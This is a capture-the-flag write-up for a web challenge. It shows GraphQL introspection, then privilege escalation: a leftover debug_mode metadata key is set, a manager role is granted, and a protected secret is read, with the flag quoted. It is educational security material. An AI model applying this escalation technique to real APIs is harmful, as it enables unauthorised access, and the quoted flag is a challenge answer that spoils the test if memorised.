# Aetherion Dynamics (web)

- **Team:** Cyber Knights
- **Members:** Ferdin varun B, Thilak C
- **Flag:** `Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}`
- **Target:** `http://34.14.161.157:8083`

## Recon

The marketing page is static. Probing common paths found a GraphQL endpoint at `/graphql` (a GET returns `Must provide query string.`, a POST with `{__typename}` returns `Query`).

An introspection query returned the full schema:

```graphql
type Query {
  me: String
  companySecret: String
  debugSqlQuery(query: String): String
  internalLogViewer(date: String, file: String): [String]
  adminPanelConfig(token: String): String
  serverTime: String
  listActiveSessions(filter: String): [String]
  systemVersion: String
}
type Mutation {
  updateMetadata(metadataJson: String!): UpdateMetadata
  promoteToManager: PromoteToManager
  resetPassword(email: String): ResetPassword
  uploadAvatar(filename: String, imageData: String): UploadAvatar
  legacyLogin(password: String, username: String): LegacyLogin
}
```

The challenge text says the real secret is "strictly for managers", the API was shipped in a hurry, and "not every developer cleaned up after themselves". The current user is `guest_employee` with role `EMPLOYEE`. Calling `companySecret` directly returns `Access Denied: Managers Only.`

## Approach

1. **Introspect `/graphql`** with the standard `__schema` query to list all queries and mutations.
2. `me` returned:

   ```
   User: guest_employee | Role: EMPLOYEE | Metadata: {"theme": "light", "notifications": true}
   ```

   so the session stores user metadata and role.
3. Tried `promoteToManager` — rejected with:

   ```
   Unauthorized: You must be a Manager or in Debug Mode.
   ```

4. Tried `updateMetadata(metadataJson: "{\"role\":\"MANAGER\"}")`. The server validated the config keys:

   ```
   Invalid Config Key: 'role'. Allowed keys are: ['theme', 'notifications', 'debug_mode']
   ```

   `debug_mode` is an allowed key — the leftover developer setting.
5. Sent `updateMetadata(metadataJson: "{\"debug_mode\": true}")` and reused the returned Flask session cookie (the session cookie stores the metadata; the server reissues it with each response).
6. With `debug_mode` active, called `promoteToManager`, which succeeded with `newRole: "MANAGER"` and updated the session role.
7. Queried `companySecret` with the manager session:

   ```
   {"data":{"companySecret":"Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}"}}
   ```

## Scripts

- `solves/aetherion-dynamics/gql_introspect.py` — full GraphQL schema introspection.
- `solves/aetherion-dynamics/gql_probe.py` — probes queries/mutations and shows the session cookie structure.
- `solves/aetherion-dynamics/gql_exploit.py` — sets `debug_mode` via `updateMetadata`, calls `promoteToManager`, then reads `companySecret`.
- `solves/aetherion-dynamics/introspection.json` — raw introspection result.

## Result

```
updateMetadata({"debug_mode": true})  -> ok
promoteToManager                      -> newRole: MANAGER
companySecret                         -> Shaastra{Wh1ch_D3v_L3ft_D3bug_M0d3_F1r3_H1m}
```
